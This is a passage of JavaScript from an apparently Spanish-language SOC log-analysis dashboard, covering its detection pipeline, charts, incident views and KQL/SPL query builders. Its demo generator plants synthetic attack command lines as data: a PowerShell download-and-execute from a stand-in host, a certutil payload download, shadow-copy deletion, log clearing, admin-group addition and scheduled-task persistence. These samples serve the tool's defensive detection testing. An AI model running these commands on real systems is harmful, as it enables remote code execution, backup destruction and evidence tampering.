  showLoading('Analizando registros', `Normalizando ${fmtN(RAW.length)} fila(s)…`);
  await tick(30);
  try {
    EVT = new Array(RAW.length);
    const CHUNK = 4000;
    for (let s0 = 0; s0 < RAW.length; s0 += CHUNK) {
      const end = Math.min(RAW.length, s0 + CHUNK);
      for (let i = s0; i < end; i++) EVT[i] = normalize(RAW[i], i);
      setLoading('Normalizando registros', `${fmtN(end)} de ${fmtN(RAW.length)} filas…`);
      await tick(0);
    }
    computeIgnored();
    ACTIVE = EVT.filter((e) => !e.ignored);
    TIMED = ACTIVE.filter((e) => !e.aprox).sort((a, b) => a.ts - b.ts);
    setLoading('Aplicando detecciones', 'Fuerza bruta, accesos, privilegios, comandos, lateralidad y anomalías…');
    await tick(20);
    const rawF = [...detectBrute(TIMED), ...detectSpray(TIMED), ...detectLogins(TIMED)];
    await tick(0);
    rawF.push(...detectEscalation(ACTIVE), ...detectCommands(ACTIVE));
    await tick(0);
    rawF.push(...detectLateral(TIMED));
    rawF.push(...detectEscaneo(TIMED));
    await tick(0);
    rawF.push(...detectAnomalies(TIMED));
    await tick(0);
    rawF.push(...detectBeacon(ACTIVE), ...detectExfil(TIMED), ...detectCustom(ACTIVE), ...detectAuditEvents(ACTIVE), ...detectPatrones(ACTIVE), ...detectCampos(TIMED));
    FINDINGS = finalizeFindings(enriquecerActivos(rawF));
    sellarDeteccion();
    buildFlags();
    buildRisk();
    IOC = buildIOC();
    setLoading('Correlacionando incidentes', 'Agrupando hallazgos por entidad y ventana de tiempo…');
    await tick(20);
    INCIDENTS = buildIncidents();
    revisarBusquedas();
    renderBase();
    renderCobertura();
    analyzed = true;
    renderOperacion();
    resetViewState();
    updateSrcLine();
    updateSideStats();
    renderCalidad();
    fillIncSelects();
    markDirty();
    renderGuia();
    if (goDash) showTab('dash'); else renderTab(currentTab());
    const ms = Math.round(performance.now() - t0);
    if (!FINDINGS.length) toast(isUiEn() ? `Analysis ready in ${ms} ms: no findings with the current rules.` : `Análisis listo en ${ms} ms: no se detectaron hallazgos con las reglas actuales.`, 'warn', 7000);
    else toast(isUiEn() ? `Analysis ready: ${fmtN(FINDINGS.length)} finding(s), ${fmtN(INCIDENTS.length)} incident(s) · ${ms} ms` : `Análisis listo: ${fmtN(FINDINGS.length)} hallazgo(s), ${fmtN(INCIDENTS.length)} incidente(s) · ${ms} ms`, 'ok', 5000);
  } catch (err) {
    console.error(err);
    toast('Error durante el análisis: ' + (err && err.message ? err.message : err), 'err', 9000);
  } finally {
    analyzing = false;
    hideLoading();
  }
}
function resetViewState() {
  if (SB.play && SB.play.timer) { clearInterval(SB.play.timer); SB.play.timer = null; }
  charts.forEach((c) => { try { c.destroy(); } catch (_) {} });
  charts = [];
  if (chTrend) { try { chTrend.destroy(); } catch (_) {} chTrend = null; }
  mTac = null;
  triChecked.clear();
  expState.page = 0;
  incFilter.limit = 12;
  triFilter.limit = 100;
  SB = { ds: null, incKey: null, inc: null, g: null, zoom: 1, px: 0, py: 0, pos: {}, sel: null, evt: null, edge: null, listFilter: null, filt: 'todos', drag: null, pan: null, moved: false };
  if ($('gInc')) $('gInc').value = '';
}
function fillIncSelects() {
  const opts = INCIDENTS.map((i) => `<option value="${i.id}">${i.id} · ${esc(i.title).slice(0, 72)}</option>`).join('');
  const g = $('gInc'), m = $('mInc');
  const pg = g.value, pm = m.value;
  g.innerHTML = '<option value="">Todos los incidentes</option>' + opts;
  m.innerHTML = opts || '<option value="">Sin incidentes</option>';
  if ([...g.options].some((o) => o.value === pg)) g.value = pg;
  if ([...m.options].some((o) => o.value === pm)) m.value = pm;
  else if (m.options.length) m.value = m.options[0].value;
}
function curInc() {
  if (!INCIDENTS.length) return null;
  const sel = $('mInc') ? $('mInc').value : '';
  return INCIDENTS.find((i) => i.id === sel) || INCIDENTS[0];
}
function generalRisk() {
  const c = { 'Crítico': 0, 'Alto': 0, 'Medio': 0, 'Bajo': 0 };
  FINDINGS.forEach((f) => { c[f.sev]++; });
  const score = Math.min(100, 25 * c['Crítico'] + 10 * c['Alto'] + 4 * c['Medio'] + c['Bajo']);
  const general = !FINDINGS.length ? 'Sin hallazgos' : c['Crítico'] ? 'Crítico' : c['Alto'] ? 'Alto' : c['Medio'] ? 'Medio' : 'Bajo';
  return { c, score, general };
}
function resumenBase() {
  const r = generalRisk();
  const abiertos = INCIDENTS.filter((i) => estadoInc(i) === 'Abierto').length;
  const top = INCIDENTS[0];
  return `Se analizaron ${fmtN(EVT.length)} registro(s) de ${fmtN(uniq(EVT.map((e) => e.user).filter(Boolean)).length)} usuario(s) y ${fmtN(uniq(EVT.map((e) => e.ip).filter(Boolean)).length)} IP(s). Se identificaron ${FINDINGS.length} hallazgo(s) agrupados en ${INCIDENTS.length} incidente(s); ${abiertos} siguen abiertos y el riesgo general es ${r.general}.`
    + (top ? ` El incidente de mayor prioridad es ${top.id} (${top.sev}): ${top.title}.` : '')
    + ' Las conclusiones se basan únicamente en los registros proporcionados.';
}

/* ---------- demo ---------- */
function generarDemo() {
  const base = new Date(); base.setHours(0, 0, 0, 0);
  const D = (day, h, m = 0, s = 0) => new Date(base.getFullYear(), base.getMonth(), base.getDate() + day, h, m, s);
  const R = [];
  const add = (t, User, SourceIP, Host, EventID, Action, Status, Process = '', LogonType = '', depto = '') => R.push({
    Timestamp: t, User, SourceIP, Host, EventID, Action, Status, Process, LogonType, Department: depto
  });
  const dep = { 'WS-FIN-01': 'Finanzas', 'WS-RH-02': 'RRHH', 'WS-TI-04': 'TI', 'SRV-FILE-01': 'TI', 'SRV-DC-01': 'TI' };
  const users = [['mlopez', '10.10.1.21', 'WS-RH-02'], ['rgomez', '10.10.1.22', 'WS-TI-04'], ['jperez', '10.10.1.20', 'WS-FIN-01']];
  for (let d = -3; d <= 0; d++) {
    users.forEach(([u, ip, h], i) => {
      for (let k = 0; k < (d === 0 ? 2 : 3); k++) add(D(d, 8 + k * 3, 10 + i), u, ip, h, '4624', 'Inicio de sesión', 'Success', '', '2', dep[h]);
    });
  }
  add(D(-1, 10), 'backup_svc', '10.10.1.50', 'SRV-FILE-01', '4663', 'Acceso a objeto', 'Success', '', '', dep['SRV-FILE-01']);
  for (let k = 0; k < 30; k++) add(D(-1, 1, k * 2), 'backup_svc', '10.10.1.50', 'SRV-FILE-01', '4663', 'Acceso a objeto', 'Success', '', '', dep['SRV-FILE-01']);
  for (let k = 0; k < 14; k++) add(D(0, 2, 10, k * 40), 'jperez', '198.51.100.23', 'SRV-DC-01', '4625', 'Fallo de inicio de sesión: contraseña incorrecta', 'Failure', '', '3', dep['SRV-DC-01']);
  add(D(0, 2, 21), 'jperez', '198.51.100.23', 'SRV-DC-01', '4624', 'Inicio de sesión exitoso', 'Success', '', '3', dep['SRV-DC-01']);
  for (let k = 0; k < 6; k++) add(D(0, 4, k * 7), ['mlopez', 'rgomez', 'admin_svc'][k % 3], '203.0.113.77', 'SRV-VPN-01', '4625', 'Fallo de inicio de sesión', 'Failure', '', '3', 'TI');
  add(D(-2, 23, 40), 'admin_svc', '10.10.1.99', 'SRV-FILE-01', '4624', 'Inicio de sesión', 'Success', '', '2', dep['SRV-FILE-01']);
  add(D(-2, 10, 5), 'rgomez', '10.10.1.99', 'WS-TI-04', '4624', 'Inicio de sesión', 'Success', '', '2', dep['WS-TI-04']);
  add(D(-2, 11, 0), 'mlopez', '10.10.1.99', 'WS-RH-02', '4624', 'Inicio de sesión', 'Success', '', '2', dep['WS-RH-02']);
  add(D(0, 2, 30), 'jperez', '198.51.100.23', 'SRV-DC-01', '4728', 'Miembro agregado a grupo de seguridad', 'Success', 'net localgroup administrators jperez /add', '', dep['SRV-DC-01']);
  add(D(0, 2, 40), 'jperez', '198.51.100.23', 'WS-FIN-01', '4688', 'Creación de proceso', 'Success', 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA', '', dep['WS-FIN-01']);
  add(D(0, 2, 44), 'jperez', '198.51.100.23', 'WS-FIN-01', '4688', 'Creación de proceso', 'Success', 'powershell -c "IEX (New-Object Net.WebClient).DownloadString(\'http://files-update.xyz/a.ps1\')"', '', dep['WS-FIN-01']);
  add(D(0, 2, 55), 'jperez', '198.51.100.23', 'WS-FIN-01', '4688', 'Creación de proceso', 'Success', 'whoami /all', '', dep['WS-FIN-01']);
  add(D(0, 3, 0), 'jperez', '198.51.100.23', 'SRV-FILE-01', '4688', 'Creación de proceso', 'Success', 'certutil -urlcache -split -f http://files-update.xyz/b.exe C:\\Windows\\Temp\\b.exe', '', dep['SRV-FILE-01']);
  add(D(0, 3, 5), 'jperez', '198.51.100.23', 'SRV-FILE-01', '4688', 'Creación de proceso', 'Success', 'vssadmin delete shadows /all /quiet', '', dep['SRV-FILE-01']);
  add(D(0, 3, 10), 'jperez', '198.51.100.23', 'SRV-DC-01', '4688', 'Creación de proceso', 'Success', 'wevtutil cl Security', '', dep['SRV-DC-01']);
  add(D(0, 2, 50), 'jperez', '198.51.100.23', 'WS-RH-02', '4624', 'Inicio de sesión de red', 'Success', '', '3', dep['WS-RH-02']);
  add(D(0, 2, 53), 'jperez', '198.51.100.23', 'SRV-FILE-01', '4624', 'Inicio de sesión de red', 'Success', '', '3', dep['SRV-FILE-01']);
  add(D(0, 2, 58), 'jperez', '198.51.100.23', 'WS-TI-04', '4624', 'Inicio de sesión de red', 'Success', '', '3', dep['WS-TI-04']);
  add(D(0, 3, 20), 'jperez', '198.51.100.23', 'WS-FIN-01', '4688', 'Creación de proceso', 'Success', 'schtasks /create /tn Updater /tr C:\\Users\\Public\\u.exe /sc minute /mo 5', '', dep['WS-FIN-01']);
  R.forEach((r) => {
    r.DetectionTime = r.User === 'jperez' ? new Date(+r.Timestamp + 8 * 60000) : '';
    r.ResponseTime = r.User === 'jperez' ? new Date(+r.Timestamp + 25 * 60000) : '';
  });
  R.forEach((r) => { r._sheet = 'DEMO'; });
  return R;
}
async function loadDemo() {
  const rows = generarDemo();
  const cols = Object.keys(rows[0]).length;
  await loadRows(rows, {
    name: 'DEMO · datos sintéticos', hash: 'demo-soc-lens-v5', size: 0,
    sheets: [{ name: 'DEMO', rows: rows.length, headerRow: 1, cols }], date1904: false
  });
}

/* ---------- render: dashboard ---------- */
function palette() {
  const cs = getComputedStyle(document.body);
  const g = (n, f) => (cs.getPropertyValue(n) || '').trim() || f;
  return { txt: g('--txt', '#e6edf7'), mut: g('--mut', '#94a3b8'), line: g('--line', '#22304d'), panel: g('--panel', '#101a2e') };
}
function destroyCharts() {
  charts.forEach((c) => { try { c.destroy(); } catch (_) {} });
  charts = [];
}
function renderKpis() {
  if (!analyzed) { $('kpis').innerHTML = ''; return; }
  const r = generalRisk(), t = tiempos();
  const abiertos = INCIDENTS.filter((i) => estadoInc(i) === 'Abierto').length;
  const criticos = INCIDENTS.filter((i) => i.sev === 'Crítico').length;
  const fmtH = (h) => h === null ? '—' : h < 1 ? `${Math.round(h * 60)} min` : `${h.toFixed(1)} h`;
  const flagged = Object.keys(FLAG).length;
  const items = [
    ['Incidentes', INCIDENTS.length, '', 'inc'],
    ['Críticos', criticos, '', 'inc'],
    ['Abiertos', abiertos, '', 'triage'],
    ['Pasos pendientes', pbPendientes(), '', 'inc'],
    ['Hallazgos', FINDINGS.length, '', 'triage'],
    ['Usuarios afectados', uniq(FINDINGS.flatMap((f) => f.users)).length, '', 'ent'],
    ['Eventos marcados', flagged, `${EVT.length ? Math.round(flagged / EVT.length * 100) : 0}${isUiEn() ? '% of total' : '% del total'}`, 'explo'],
    ['Detección / respuesta', fmtH(t.mttd) + ' / ' + fmtH(t.mttr), '', 'rep']
  ];
  $('kpis').innerHTML = items.map(([a, b, small, go], i) => `<button class="kpi" type="button" data-go="${go}" data-style="animation-delay:${i * .03}s" aria-label="${esc(tr(a))}: ${esc(b)}">
    <span>${esc(tr(a))}</span><b ${typeof b === 'number' ? `data-n="${b}"` : ''}>${typeof b === 'number' ? 0 : esc(b)}</b>${small ? `<small>${esc(small)}</small>` : ''}</button>`).join('');
  $$('#kpis [data-n]').forEach((el) => countUp(el, +el.dataset.n));
  $('gDesc').textContent = FINDINGS.length ? `${FINDINGS.length} hallazgo(s) en ${INCIDENTS.length} incidente(s).` : 'Sin hallazgos con las reglas actuales.';
}
function countUp(el, to) {
  if (window.matchMedia && matchMedia('(prefers-reduced-motion: reduce)').matches) { el.textContent = fmtN(to); return; }
  const t0 = performance.now();
  const step = (t) => { const p = Math.min(1, (t - t0) / 650); el.textContent = fmtN(Math.round(to * p)); if (p < 1) requestAnimationFrame(step); };
  requestAnimationFrame(step);
}
function filterIncidentsBySeverity(sev) {
  if (!sev) return;
  incFilter = { sev, status: '', q: '', limit: 12 };
  if ($('incSev')) $('incSev').value = sev;
  if ($('incState')) $('incState').value = '';
  if ($('incQ')) $('incQ').value = '';
  showTab('inc');
  renderIncidentes();
}
function clearIncidentFilters() {
  incFilter = { sev: '', status: '', q: '', limit: 12 };
  if ($('incSev')) $('incSev').value = '';
  if ($('incState')) $('incState').value = '';
  if ($('incQ')) $('incQ').value = '';
  renderIncidentes();
}
/* Etiquetas de los gráficos (canvas): en inglés se traducen con el mismo diccionario que el resto de la interfaz. */
function trC(s) {
  return (window.isUiEn && window.isUiEn() && window.SOC_I18N_TRANSLATE) ? window.SOC_I18N_TRANSLATE(s) : s;
}
function sevConfig() {
  const p = palette();
  const sevs = ['Crítico', 'Alto', 'Medio', 'Bajo'];
  return {
    type: 'doughnut',
    data: { labels: sevs.map(trC), datasets: [{ data: sevs.map((s) => INCIDENTS.filter((i) => i.sev === s).length), backgroundColor: sevs.map((s) => COL[s]), borderWidth: 0 }] },
    options: {
      responsive: true, maintainAspectRatio: false, cutout: '62%',
      onClick: (evt, els) => { if (els.length) filterIncidentsBySeverity(sevs[els[0].index]); },
      onHover: (evt, els) => { if (evt.native && evt.native.target) evt.native.target.style.cursor = els.length ? 'pointer' : 'default'; },
      plugins: { legend: { position: 'bottom', labels: { color: p.mut, boxWidth: 10, font: { size: 11 } }, onClick: (evt, item, legend) => filterIncidentsBySeverity(sevs[item.index]) } }
    }
  };
}
function topType(f) { return f.cat === 'Comandos y procesos' ? f.title : f.cat; }
function topConfig() {
  const p = palette();
  const tipos = Object.entries(FINDINGS.reduce((m, f) => { const k = topType(f); m[k] = (m[k] || 0) + 1; return m; }, {})).sort((a, b) => b[1] - a[1]).slice(0, 5).map((x) => x[0]);
  return {
    type: 'bar',
    data: { labels: tipos.map(trC), datasets: [{ label: trC('Hallazgos'), data: tipos.map((t) => FINDINGS.filter((f) => topType(f) === t).length), backgroundColor: '#22d3ee88', borderColor: '#22d3ee', borderWidth: 1, borderRadius: 6 }] },
    options: { responsive: true, maintainAspectRatio: false, indexAxis: 'y', plugins: { legend: { display: false } }, scales: { x: { ticks: { color: p.mut, precision: 0 }, grid: { color: p.line } }, y: { ticks: { color: p.txt, font: { size: 10 } }, grid: { display: false } } } }
  };
}
function entConfig() {
  const p = palette();
  const ent = Object.entries(RISK).sort((a, b) => b[1].score - a[1].score).slice(0, 8);
  return {
    type: 'bar',
    data: { labels: ent.map(([k]) => trC(k.replace(':', ': '))), datasets: [{ label: trC('Puntaje'), data: ent.map(([, v]) => v.score), backgroundColor: ent.map(([k]) => k.startsWith('IP') ? '#f9731688' : k.startsWith('Usuario') ? '#8b5cf688' : '#22d3ee88'), borderRadius: 6 }] },
    options: { responsive: true, maintainAspectRatio: false, indexAxis: 'y', plugins: { legend: { display: false } }, scales: { x: { ticks: { color: p.mut }, grid: { color: p.line } }, y: { ticks: { color: p.txt, font: { size: 10 } }, grid: { display: false } } } }
  };
}
function hostConfig() {
  const p = palette();
  const flagged = EVT.filter((e) => FLAG[e.id]);
  const hosts = [...flagged.reduce((m, e) => { const h = hostOf(e); if (h) m.set(h, (m.get(h) || 0) + 1); return m; }, new Map())].sort((a, b) => b[1] - a[1]).slice(0, 8);
  return {
    type: 'bar',
    data: { labels: hosts.map((h) => h[0]), datasets: [{ label: trC('Eventos con hallazgo'), data: hosts.map((h) => h[1]), backgroundColor: '#f9731688', borderColor: '#f97316', borderWidth: 1, borderRadius: 6 }] },
    options: { responsive: true, maintainAspectRatio: false, plugins: { legend: { display: false } }, scales: { x: { ticks: { color: p.mut, font: { size: 10 } }, grid: { display: false } }, y: { ticks: { color: p.mut, precision: 0 }, grid: { color: p.line } } } }
  };
}
function deptConfig() {
  const p = palette();
  const flagged = EVT.filter((e) => FLAG[e.id]);
  const dept = [...flagged.reduce((m, e) => { if (e.dept) m.set(e.dept, (m.get(e.dept) || 0) + 1); return m; }, new Map())].sort((a, b) => b[1] - a[1]).slice(0, 8);
  return {
    type: 'bar',
    data: { labels: dept.map((d) => d[0]), datasets: [{ label: trC('Eventos con hallazgo'), data: dept.map((d) => d[1]), backgroundColor: '#8b5cf688', borderColor: '#8b5cf6', borderWidth: 1, borderRadius: 6 }] },
    options: { responsive: true, maintainAspectRatio: false, indexAxis: 'y', plugins: { legend: { display: false } }, scales: { x: { ticks: { color: p.mut, precision: 0 }, grid: { color: p.line } }, y: { ticks: { color: p.txt, font: { size: 10 } }, grid: { display: false } } } }
  };
}
function trendConfig() {
  const p = palette();
  const mode = $('gran').value;
  const keyOf = (d) => {
    if (mode === 'hora') return fmt(d).slice(0, 13) + ':00';
    if (mode === 'mes') return fmt(d).slice(0, 7);
    if (mode === 'semana') { const x = new Date(d); const day = (x.getDay() + 6) % 7; x.setDate(x.getDate() - day); return fmtDay(x); }
    return fmtDay(d);
  };
  const all = new Map(), flg = new Map();
  TIMED.forEach((e) => {
    if (e.aprox) return;
    const k = keyOf(e.ts);
    all.set(k, (all.get(k) || 0) + 1);
    if (FLAG[e.id]) flg.set(k, (flg.get(k) || 0) + 1);
  });
  const keys = [...all.keys()].sort();
  return {
    type: 'bar',
    data: {
      labels: keys,
      datasets: [
        { label: trC('Eventos'), data: keys.map((k) => all.get(k)), backgroundColor: '#22d3ee77', borderColor: '#22d3ee', borderWidth: 1, borderRadius: 4 },
        { label: trC('Con hallazgo'), data: keys.map((k) => flg.get(k) || 0), backgroundColor: '#f43f5ecc', borderColor: '#f43f5e', borderWidth: 0, borderRadius: 4 }
      ]
    },
    options: {
      responsive: true, maintainAspectRatio: false,
      plugins: { legend: { labels: { color: p.mut, boxWidth: 10 } } },
      scales: { x: { ticks: { color: p.mut, maxRotation: 45, autoSkip: true, font: { size: 9 } }, grid: { color: p.line } }, y: { ticks: { color: p.mut, precision: 0 }, grid: { color: p.line } } }
    }
  };
}
function makeChart(id, cfg) {
  if (!libStatus().chart) return null;
  const el = $(id); if (!el) return null;
  try { const c = new Chart(el, cfg); charts.push(c); return c; } catch (e) { console.warn(e); return null; }
}
function renderDash() {
  if (!analyzed) return;
  destroyCharts();
  const r = generalRisk(), q = calidad();
  $('warn').hidden = !q.faltan.length && !q.ignored;
  $('warn').textContent = [
    q.faltan.length ? `Columnas no encontradas: ${q.faltan.join(', ')}. Las detecciones que las necesitan se omitieron; puedes corregirlas en Ajustes.` : '',
    q.ignored ? `${fmtN(q.ignored)} evento(s) excluido(s) por las listas de exclusión.` : ''
  ].filter(Boolean).join(' ');
  renderKpis();
  $('gauge').style.strokeDashoffset = 339.3 * (1 - r.score / 100);
  $('gScore').textContent = r.score;
  $('gLbl').textContent = r.general === 'Sin hallazgos' ? 'Sin hallazgos' : 'Riesgo ' + r.general.toLowerCase();
  if (libStatus().chart) {
    makeChart('cSev', sevConfig());
    makeChart('cTop', topConfig());
    makeChart('cEnt', entConfig());
    makeChart('cHost', hostConfig());
    const dept = deptConfig();
    const hasDept = dept.data.labels.length > 0;
    $('cardDept').hidden = !hasDept;
    if (hasDept) makeChart('cDept', dept);
    renderTrend();
  }
  $('prio').innerHTML = INCIDENTS.slice(0, 6).map((i) => `<tr data-inc="${i.id}" tabindex="0"><td>${i.id}</td><td><span class="badge ${i.sev}">${i.sev}</span></td><td>${esc(i.title)}</td><td>${estadoInc(i)}</td><td>${esc((isUiEn() ? decideEn : decide)(i).nivel)}</td></tr>`).join('')
    || '<tr><td colspan="5">Sin incidentes con las reglas actuales.</td></tr>';
}
function renderTrend() {
  if (!analyzed) return;
  if (chTrend) { try { chTrend.destroy(); } catch (_) {} chTrend = null; }
  if (!libStatus().chart) return;
  const el = $('cTrend'); if (!el) return;
  try { chTrend = new Chart(el, trendConfig()); } catch (e) { console.warn(e); }
}

/* ---------- render: incidentes ---------- */
function evTable(list, limit = 10) {
  const rows = list.slice(0, limit);
  return `<div class="table-wrap"><table><caption class="sr-only">Evidencia</caption><thead><tr><th scope="col">Fecha/hora</th><th scope="col">Usuario</th><th scope="col">IP</th><th scope="col">Origen</th><th scope="col">Destino</th><th scope="col">Detalle</th></tr></thead><tbody>
    ${rows.map((e) => `<tr><td>${e.aprox ? 'sin fecha' : fmt(e.ts)}</td><td>${esc(e.user)}</td><td>${esc(e.ip)}</td><td>${esc(e.host)}</td><td>${esc(e.dest)}</td><td>${esc(e.detail)}</td></tr>`).join('')}
    </tbody></table></div>${list.length > limit ? `<p class="muted">${isUiEn() ? `Showing ${limit} of ${fmtN(list.length)} evidence items.` : `Se muestran ${limit} de ${fmtN(list.length)} evidencias.`}</p>` : ''}`;
}
function chips(list, cls = '') {
  return list.length ? list.map((x) => `<span class="chip ${cls}">${esc(x)}</span>`).join('') : '<span class="muted">—</span>';
}
function fx(f) { return isUiEn() ? findingEn(f) : { title: f.title, desc: f.desc, justification: f.justification, accion: f.accion }; }
function incCard(inc) {
  const en = isUiEn();
  const d = en ? decideEn(inc) : decide(inc), rem = en ? remediacionEn(inc) : remediacion(inc);
  return `<article class="card inc" data-style="--c:${COL[inc.sev]}">
    <div class="inc-head">
      <div data-style="min-width:0">
        <div class="inc-meta"><span>${inc.id}</span><span>·</span><span>${tr(estadoInc(inc))}</span><span>·</span><span>${inc.findings.length} ${tr('hallazgo(s)')}</span><span>·</span><span>${fmtN(inc.eventCount)} ${tr('evento(s)')}</span><span class="pill">${tr('Riesgo')} ${inc.risk}/100</span></div>
        <h2 data-inc="${inc.id}" tabindex="0">${esc(en ? incidentTitleEn(inc) : inc.title)}</h2>
      </div>
      <span class="badge ${inc.sev}">${tr(inc.sev)}</span>
    </div>
    <div class="inc-sub"><span>${inc.t0 ? fmt(inc.t0) : '—'} → ${inc.t1 ? fmt(inc.t1) : '—'}</span>${inc.hasSuccess ? '<span class="pill">' + tr('Acceso exitoso observado') + '</span>' : ''}</div>
    <p data-style="margin:2px 0 4px;font-size:12.5px">${esc(en ? narrativaEn(inc) : narrativa(inc))}</p>
    <div class="chain"><b class="muted small">${tr('Cadena:')}</b> ${inc.tactics.map((t) => `<span class="chip t">${esc(t)}</span>`).join('<span class="arrow">→</span>') || '<span class="muted">—</span>'}</div>
    <div class="g2" data-style="margin-top:4px">
      <div><b class="muted small">${tr('Usuarios')}</b><br>${chips(inc.users)}</div>
      <div><b class="muted small">${tr('Origen / equipos')}</b><br>${chips(inc.ips)} ${chips(inc.hosts)}</div>
    </div>
    <div class="dec"><b>${tr('Decisión sugerida')}: ${esc(d.nivel)}</b> <span class="muted">· ${tr('Confianza')} ${esc(d.confianza)}</span><br>${esc(d.accion)}</div>
    <div class="row" data-style="justify-content:flex-start;margin:6px 0 4px">
      <button class="ghost sm" type="button" data-open-inc="${inc.id}">📋 ${tr('Playbook y notas')}</button>
      <button class="ghost sm" type="button" data-open-events="${inc.id}">🕘 ${tr('Ver')} ${fmtN(inc.eventCount)} ${tr('evento(s)')}</button>
      <button class="ghost sm" type="button" data-map-inc="${inc.id}">🗺️ ${tr('Abrir mapa')}</button>
    </div>
    <h3>${tr('Hallazgos (de mayor a menor criticidad)')}</h3>
    ${inc.findings.map((f, i) => `<details class="hall finding" ${i === 0 ? 'open' : ''}>
      <summary><span class="badge ${f.sev}">${tr(f.sev)}</span> <span>${esc(fx(f).title)}</span> <span class="muted">· ${esc(f.tactic)} · ${esc(f.mitre.join(', ') || '—')} · ${fmtN(f.evidenceTotal)} ev.</span></summary>
      <p><b>${tr('Qué pasó:')}</b> ${esc(fx(f).desc)}</p>
      <p><b>${tr('Por qué esta criticidad:')}</b> ${esc(fx(f).justification)}</p>
      <p><b>${tr('Remediación:')}</b> ${esc(fx(f).accion || (PLAN[f.cat] || {}).c || '')}</p>
      ${evTable(f.evidence, 5)}
      <div data-style="margin-top:6px"><button class="ghost sm" type="button" data-fkey="${esc(f.key)}">${tr('Ver ficha completa y evidencias')}</button>
      <button class="ghost sm" type="button" data-copy-finding="${esc(f.key)}">⧉ ${tr('Copiar resumen')}</button></div>
    </details>`).join('')}
    <h3>${tr('Remediación del incidente')}</h3>
    <div class="g3">
      <div><b class="muted">${tr('Contener ahora')}</b><ol class="small">${rem.contener.map((x) => `<li>${esc(x)}</li>`).join('')}</ol></div>
      <div><b class="muted">${tr('Investigar')}</b><ol class="small">${rem.investigar.map((x) => `<li>${esc(x)}</li>`).join('')}</ol></div>
      <div><b class="muted">${tr('Prevenir')}</b><ol class="small">${rem.prevenir.map((x) => `<li>${esc(x)}</li>`).join('')}</ol></div>
    </div>
  </article>`;
}
function renderIncidentes() {
  const q = low(incFilter.q);
  const list = INCIDENTS.filter((i) => {
    if (incFilter.sev && i.sev !== incFilter.sev) return false;
    if (incFilter.status && estadoInc(i) !== incFilter.status) return false;
    if (q) {
      const hay = low([i.id, i.title, ...i.users, ...i.ips, ...i.hosts, ...i.findings.map((f) => f.title)].join(' '));
      if (!hay.includes(q)) return false;
    }
    return true;
  });
  $('incCount').textContent = `${list.length} de ${INCIDENTS.length} incidente(s)`;
  $('incList').innerHTML = list.slice(0, incFilter.limit).map(incCard).join('')
    || `<div class="card"><div class="empty"><b>Sin incidentes para este filtro</b>Prueba a limpiar la búsqueda o cambia la criticidad.<div data-style="margin-top:10px"><button class="ghost sm" type="button" data-inc-reset="1">Ver todos los incidentes</button></div></div></div>`;
  const more = $('incMore');
  more.hidden = list.length <= incFilter.limit;
  more.textContent = `Mostrar más (${Math.max(0, list.length - incFilter.limit)} restantes)`;
  dirty.delete('inc');
}
/* Consultas de alcance para un incidente: mismas cuentas, IP y equipos en la ventana del incidente (con 30 min de margen). No se ejecutan. */
const kqlStr = (v) => '"' + String(v).replace(/\\/g, '\\\\').replace(/"/g, '\\"') + '"';
const splStr = (v) => '"' + String(v).replace(/\\/g, '\\\\').replace(/"/g, '\\"') + '"';
function consultasAlcance(inc) {
  const margen = 30 * 60000;
  const users = (inc.users || []).filter(Boolean), ips = (inc.ips || []).filter(Boolean), hosts = (inc.hosts || []).filter(Boolean);
  if (!users.length && !ips.length && !hosts.length) return null;
  const hasT = inc.t0 && inc.t1;
  const ini = hasT ? new Date(+inc.t0 - margen) : null, fin = hasT ? new Date(+inc.t1 + margen) : null;
  const ventana = hasT ? `${ini.toISOString()} a ${fin.toISOString()}` : L('sin fechas válidas (7 días)', 'no valid dates (7 days)');
  const kqlTiempo = hasT ? [`let inicio = datetime(${ini.toISOString()}); let fin = datetime(${fin.toISOString()});`] : [];
  const kqlRango = hasT ? '| where TimeGenerated between (inicio .. fin)' : '| where TimeGenerated >= ago(7d)';
  const splRango = hasT ? ` earliest=${Math.floor(ini / 1000)} latest=${Math.floor(fin / 1000)}` : ' earliest=-7d';
  const bloques = [];
  // Windows: SecurityEvent (KQL) e index=wineventlog (SPL)
  const winKql = [...kqlTiempo, 'SecurityEvent', kqlRango];
  const winCl = [];
  if (users.length) winKql.push(`| where Account has_any (${users.map(kqlStr).join(', ')})`), winCl.push(...users.map((u) => `Account_Name=${splStr(u)}`));
  if (ips.length) winKql.push(`| where IpAddress has_any (${ips.map(kqlStr).join(', ')})`), winCl.push(...ips.map((ip) => `Source_Network_Address=${splStr(ip)}`));
  if (hosts.length) winKql.push(`| where Computer has_any (${hosts.map(kqlStr).join(', ')})`), winCl.push(...hosts.map((h) => `ComputerName=${splStr(h)}`));
  winKql.push('| project TimeGenerated, Account, IpAddress, Computer, EventID, Activity', '| order by TimeGenerated asc');
  bloques.push({ tipo: 'KQL', titulo: 'KQL · Windows (SecurityEvent)', texto: winKql.join('\n') });
  bloques.push({ tipo: 'SPL', titulo: 'SPL · Windows (index=wineventlog)', texto: ['index=wineventlog' + splRango, '| search (' + winCl.join(' OR ') + ')', '| table _time Account_Name Source_Network_Address ComputerName EventCode', '| sort _time'].join('\n') });
  // Firewall: solo si hay IP. CommonSecurityLog (KQL) e index=firewall (SPL)
  if (ips.length) {
    const fwKql = [...kqlTiempo, 'CommonSecurityLog', kqlRango, `| where SourceIP has_any (${ips.map(kqlStr).join(', ')}) or DestinationIP has_any (${ips.map(kqlStr).join(', ')})`, '| project TimeGenerated, SourceIP, DestinationIP, DeviceAction, SentBytes', '| order by TimeGenerated asc'];
    const fwCl = ips.flatMap((ip) => [`src_ip=${splStr(ip)}`, `dest_ip=${splStr(ip)}`]);
    bloques.push({ tipo: 'KQL', titulo: 'KQL · Firewall (CommonSecurityLog)', texto: fwKql.join('\n') });
    bloques.push({ tipo: 'SPL', titulo: 'SPL · Firewall (index=firewall)', texto: ['index=firewall' + splRango, '| search (' + fwCl.join(' OR ') + ')', '| table _time src_ip dest_ip action bytes_out', '| sort _time'].join('\n') });
  }
  // Linux: Syslog (KQL) e index=linux (SPL), para cuentas y equipos
  if (users.length || hosts.length) {
    const linKql = [...kqlTiempo, 'Syslog', kqlRango];
    const linCl = [];
    if (hosts.length) linKql.push(`| where Computer has_any (${hosts.map(kqlStr).join(', ')})`), linCl.push(...hosts.map((h) => `host=${splStr(h)}`));
    if (users.length) linKql.push(`| where SyslogMessage has_any (${users.map(kqlStr).join(', ')})`), linCl.push(...users.map((u) => `user=${splStr(u)}`));
